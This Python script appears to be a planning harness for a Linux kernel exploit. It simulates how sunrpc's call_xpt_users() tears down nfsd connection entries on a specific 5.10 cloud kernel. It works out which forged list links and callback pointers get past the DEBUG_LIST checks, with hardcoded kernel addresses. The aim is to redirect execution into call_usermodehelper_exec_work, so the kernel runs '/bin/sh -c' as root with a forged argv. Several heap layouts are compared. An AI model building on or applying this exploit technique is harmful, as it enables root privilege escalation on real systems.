#!/usr/bin/env python3
"""Pure model of net/sunrpc call_xpt_users() on 5.10.0-46-cloud-amd64.

Everything here is derived from the disassembly, not from memory:

  svc_delete_xprt+0xc3..0x127 (sunrpc.ko, function at +0x2ed80):
    lea 0x1e0(%rbx),%r12            ; &xprt->xpt_users
    lea 0x70(%rbx),%r13             ; &xprt->xpt_lock
    call _raw_spin_lock
  loop:
    mov 0x1e0(%rbx),%rax ; cmp %rax,%r12 ; je unlock
    mov 0x1e0(%rbx),%rbp            ; u = head->next
    call __list_del_entry_valid(rbp); if (!al) skip unlink
    unlink: rdx=u->next, rax=u->prev, *(rdx+8)=rax, *(rax)=rdx
    rax = 0x10(%rbp)                ; u->callback  (loaded before the self-link)
    u->next = u ; u->prev = u       ; INIT_LIST_HEAD
    call *rax with rdi = rbp        ; u->callback(u)
    jmp loop
  unlock: spin_unlock ; svc_xprt_put(xprt)

  __list_del_entry_valid (vmlinux 0xffffffff814fc410) -> bool:
    next = entry->next ; prev = entry->prev
    next == 0            -> BUG "next is NULL"
    prev == 0            -> BUG "prev is NULL"
    next == LIST_POISON1 -> BUG
    prev == LIST_POISON2 -> BUG
    next->prev != entry  -> BUG "next->prev should be ..."
    prev->next != entry  -> BUG "prev->next should be ..."
  every cold path is "printk(); ud2" => fatal BUG, not a warning.
  reg/unreg: list_add() in register_xpt_user (LIFO) and list_del_init() in
  unregister_xpt_user; both are also DEBUG_LIST-checked (nfsd.ko+0x30248).
"""
CN = 0x40
XU = 0x18                     # &conn->cn_xpt_user inside the 64-byte chunk
U_NX, U_PR, U_CB = 0x18, 0x20, 0x28
CN_XPRT, CN_SESSION, CN_FLAGS = 0x10, 0x30, 0x38
SI_PATH, SI_ARGV, SI_ENVP, SI_WAIT = 0x28, 0x30, 0x38, 0x40
SI_INIT, SI_CLEANUP, SI_COMPLETE = 0x48, 0x50, 0x20
POISON1, POISON2 = 0xdead000000000100, 0xdead000000000122

K = 0xFFFF_8880_0000_0000
X1 = K + 0x1000_0000
X2 = K + 0x1100_0000
HEAD1, HEAD2 = X1 + 0x1E0, X2 + 0x1E0
SES = K + 0x2000_0000
CLP = K + 0x3000_0000
CUMH = 0xFFFF_FFFF_8109_CDC0            # call_usermodehelper_exec_work
SH = 0xFFFF_FFFF_8207_53D1              # "/bin/sh"
RETFN = 0xFFFF_FFFF_8100_01A0           # some function that just returns


class Bug(Exception):
    pass


class Kmem:
    def __init__(self):
        self.chunk = {}
        self.static = {SH: b"/bin/sh\0", SES: bytes(0x1000), CLP: bytes(0x1000)}

    def _blk(self, addr):
        c = addr & ~(CN - 1)
        return c, self.chunk.setdefault(c, bytearray(CN))

    def get(self, addr, n):
        base = max(a for a in self.static if a <= addr) if any(
            a <= addr for a in self.static) else None
        if base is not None and addr < base + len(self.static[base]):
            off = addr - base
            return self.static[base][off:off + n]
        c, blk = self._blk(addr)
        off = addr - c
        if off + n > CN:
            raise Bug("read %d bytes at %#x crosses a 64-byte object" % (n, addr))
        return bytes(blk[off:off + n])

    def q(self, a):
        return int.from_bytes(self.get(a, 8), "little")

    def d(self, a):
        return int.from_bytes(self.get(a, 4), "little")

    def wq(self, a, v):
        c, blk = self._blk(a)
        blk[a - c:a - c + 8] = (v & (2**64 - 1)).to_bytes(8, "little")

    def put(self, a, data, fill=0):
        assert a % CN == 0
        self.chunk[a] = bytearray(data + bytes([fill]) * (CN - len(data)))

    def cstr(self, a, limit=40):
        out = b""
        for i in range(limit):
            b = self.get(a + i, 1)
            if b == b"\0":
                break
            out += b
        return out


def list_add(km, new, head):
    nxt = km.q(head) or head
    km.wq(new, nxt)
    km.wq(new + 8, head)
    km.wq(nxt + 8, new)
    km.wq(head, new)


def list_del(km, e):
    nxt, prv = km.q(e), km.q(e + 8)
    km.wq(prv, nxt)
    km.wq(nxt + 8, prv)


def valid_del(km, e):
    nxt, prv = km.q(e), km.q(e + 8)
    if nxt == 0:
        raise Bug("list_del corruption, %#x->next is NULL" % e)
    if prv == 0:
        raise Bug("list_del corruption, %#x->prev is NULL" % e)
    if nxt == POISON1:
        raise Bug("next is LIST_POISON1")
    if prv == POISON2:
        raise Bug("prev is LIST_POISON2")
    if km.q(nxt + 8) != e:
        raise Bug("list_del corruption. next->prev should be %#x, but was %#x" % (e, km.q(nxt + 8)))
    if km.q(prv) != e:
        raise Bug("list_del corruption. prev->next should be %#x, but was %#x" % (e, km.q(prv)))


def walk(km, head):
    cur, seen = (km.q(head) or head), set()
    while cur != head and cur not in seen:
        seen.add(cur)
        yield cur
        cur = km.q(cur) or head


class Sim:
    def __init__(self):
        self.km = Kmem()
        for h in (HEAD1, HEAD2):
            self.km.wq(h, h)
            self.km.wq(h + 8, h)

    def conn(self, addr, head=HEAD1, ses=SES):
        km = self.km
        km.chunk[addr] = bytearray(CN)
        km.wq(addr + CN_XPRT, head - 0x1E0)
        km.wq(addr + CN_SESSION, ses)
        km.wq(addr + U_CB, 0xdead)                  # nfsd4_conn_lost (symbolic)
        km.wq(addr + U_NX, addr + XU)               # INIT_LIST_HEAD in alloc_conn
        km.wq(addr + U_PR, addr + XU)
        list_add(km, addr + XU, head)               # register_xpt_user
        # nfsd4_hash_conn -> list_add(&conn->cn_persession, &ses->se_conns)
        list_add(km, addr, ses + 0x98)

    def teardown(self, head=HEAD1):
        km = self.km
        trace = []
        for _ in range(20):
            first = km.q(head)
            if first == head:
                trace.append("head empty -> spin_unlock -> svc_xprt_put")
                return trace
            u = first
            valid_del(km, u)                        # DEBUG_LIST -> fatal Bug
            nxt, prv = km.q(u), km.q(u + 8)
            list_del(km, u)
            cb = km.q(u + 0x10)
            km.wq(u, u)
            km.wq(u + 8, u)
            conn = u - XU
            tag = "real " if cb == 0xdead else "FORGED"
            trace.append("%s conn=%#x cb=%#x   unlink(%#x<-%#x->%#x)  head->next=%#x"
                         % (tag, conn, cb, prv, u, km.q(u) if False else nxt, km.q(head)))
            if cb == 0xdead:
                ses = km.q(conn + CN_SESSION)
                trace.append("     nfsd4_conn_lost: ses=%#x clp=%#x free_conn()" % (ses, CLP))
            elif cb == RETFN:
                trace.append("     benign stub: returns immediately (must not touch rdi)")
            else:
                trace += ["     " + s for s in self.umh(u)]
        raise Bug("call_xpt_users does not terminate")

    def umh(self, u):
        km, out = self.km, []
        wait, init = km.d(u + SI_WAIT), km.q(u + SI_INIT)
        path, argv, envp = km.q(u + SI_PATH), km.q(u + SI_ARGV), km.q(u + SI_ENVP)
        out.append("umh_exec_work(sub_info=%#x): wait=%#x init=%#x complete=%#x"
                   % (u, wait, init, km.q(u + SI_COMPLETE)))
        if wait & 2:
            out.append("  !! wait & UMH_WAIT_PROC -> kernel_wait path")
        if init:
            out.append("  !! init != 0 -> exec_async CALLS %#x  (fatal)" % init)
        try:
            out.append("  path=%r argv=%r envp=%#x"
                       % (km.cstr(path), [km.cstr(km.q(argv + 8 * i)).decode("latin1")
                                          for i in range(3) if km.q(argv + 8 * i)],
                          envp))
        except Bug as e:
            out.append("  !! argv unreadable: %s" % e)
        if not init and not wait & 2:
            out.append("  -> kernel_thread(exec_async, sub_info, CLONE_PARENT|SIGCHLD)"
                       " : root /bin/sh -c runs")
        return out


def spill(km, s, argv, cmd=8):
    """sub_info spill placed at A+0x40: path/argv/envp/wait/init/cleanup/data."""
    km.wq(s + 0x00, SH)
    km.wq(s + 0x08, argv)
    km.wq(s + 0x10, 0)
    km.wq(s + 0x18, 0)          # wait
    km.wq(s + 0x20, 0)          # init
    km.wq(s + 0x28, 0)          # cleanup
    km.wq(s + 0x30, 0)          # data


def argv_blob(km, t, cmd=b"id>/tmp/p"):
    km.put(t, bytes(CN))
    km.wq(t + 0x00, SH)
    km.wq(t + 0x08, t + 0x20)
    km.wq(t + 0x10, t + 0x23)
    km.wq(t + 0x18, 0)
    km.chunk[t][0x20:0x23] = b"-c\0"
    km.chunk[t][0x23:0x23 + len(cmd)] = cmd


def show(label, fn):
    print("\n=== " + label)
    try:
        fn()
    except Bug as e:
        print("   !! FATAL: %s" % e)


P, A, S, T, N = [K + 0x500_0000 + i * CN for i in range(5)]
OFF1, OFF2 = K + 0x700_0000, K + 0x700_0040     # chunks not on x1's list


def s_plan():
    s = Sim()
    for c in (P, A, S, T, N):
        s.conn(c)
    print("   real list:", " -> ".join("%#x" % e for e in walk(s.km, HEAD1)))
    s.km.put(A, bytes(CN))
    s.km.wq(A + U_NX, N + XU)               # plan: list.next = N
    s.km.wq(A + U_PR, P + XU)               # plan: list.prev = P
    s.km.wq(A + U_CB, CUMH)
    spill(s.km, S, T)                       # chunk S = sub_info spill
    argv_blob(s.km, T)                      # chunk T = argv/strings
    for l in s.teardown():
        print("   " + l)


def s_plan_links_only():
    """only A forged with the plan's links, S and T left real."""
    s = Sim()
    for c in (P, A, S, T, N):
        s.conn(c)
    s.km.put(A, bytes(CN))
    s.km.wq(A + U_NX, N + XU)
    s.km.wq(A + U_PR, P + XU)
    s.km.wq(A + U_CB, CUMH)
    for l in s.teardown():
        print("   " + l)


def s_copy_real():
    """correct: keep A's real links, spill chunk is NOT on x1's list."""
    s = Sim()
    for c in (P, A, T, N):                  # note: A+0x40 is not a conn of x1
        s.conn(c)
    s.conn(S, HEAD2)                        # S is x2's conn -> off x1's list
    print("   real list:", " -> ".join("%#x" % e for e in walk(s.km, HEAD1)))
    nx, pr = s.km.q(A + U_NX), s.km.q(A + U_PR)
    s.km.put(A, bytes(CN))
    s.km.wq(A + U_NX, nx)                   # unchanged real value
    s.km.wq(A + U_PR, pr)                   # unchanged real value
    s.km.wq(A + U_CB, CUMH)
    spill(s.km, S, OFF1)                    # spill = A+0x40, off-list
    argv_blob(s.km, OFF1)
    for l in s.teardown():
        print("   " + l)


def s_copy_real_spill_onlist():
    """same, but the chunk at A+0x40 is a live conn of the same xprt."""
    s = Sim()
    for c in (P, A, S, T, N):
        s.conn(c)
    nx, pr = s.km.q(A + U_NX), s.km.q(A + U_PR)
    s.km.put(A, bytes(CN))
    s.km.wq(A + U_NX, nx)
    s.km.wq(A + U_PR, pr)
    s.km.wq(A + U_CB, CUMH)
    spill(s.km, S, OFF1)
    argv_blob(s.km, OFF1)
    for l in s.teardown():
        print("   " + l)


def s_bridge():
    """T jumps over S so S can be the (skipped) spill chunk."""
    s = Sim()
    for c in (P, A, S, T, N):
        s.conn(c)
    print("   real list:", " -> ".join("%#x" % e for e in walk(s.km, HEAD1)))
    t_pr = s.km.q(T + U_PR)                 # real value, N+0x18: N's check needs it
    argv_blob(s.km, OFF1)
    spill(s.km, S, OFF1)                    # S keeps wait=0/init=0 (skipped)
    s.km.put(A, bytes(CN))
    s.km.wq(A + U_NX, P + XU)               # real successor (older conn)
    s.km.wq(A + U_PR, T + XU)               # == T->list.next at T's check
    s.km.wq(A + U_CB, CUMH)
    s.km.put(T, bytes(CN))
    s.km.wq(T + U_NX, A + XU)               # skip S
    s.km.wq(T + U_PR, t_pr)
    s.km.wq(T + U_CB, RETFN)                # must be a "return" function
    for l in s.teardown():
        print("   " + l)


def s_singleton():
    s = Sim()
    s.conn(A)
    s.km.wq(A + U_NX, HEAD1)
    s.km.wq(A + U_PR, HEAD1)
    s.km.wq(A + U_CB, CUMH)
    s.conn(S, HEAD2)                        # spill chunk off this list
    spill(s.km, S, OFF1)
    argv_blob(s.km, OFF1)
    for l in s.teardown():
        print("   " + l)


for label, fn in [
    ("0. singleton (current free_chain.py layout_A)", s_singleton),
    ("1. PLAN AS WRITTEN (A/S/T forged, P/N real)", s_plan),
    ("2. plan links only (S,T real)", s_plan_links_only),
    ("3. copy REAL links, spill chunk off-list", s_copy_real),
    ("4. copy real links, spill chunk = live conn", s_copy_real_spill_onlist),
    ("5. skip-bridge (T jumps over S)", s_bridge),
]:
    show(label, fn)
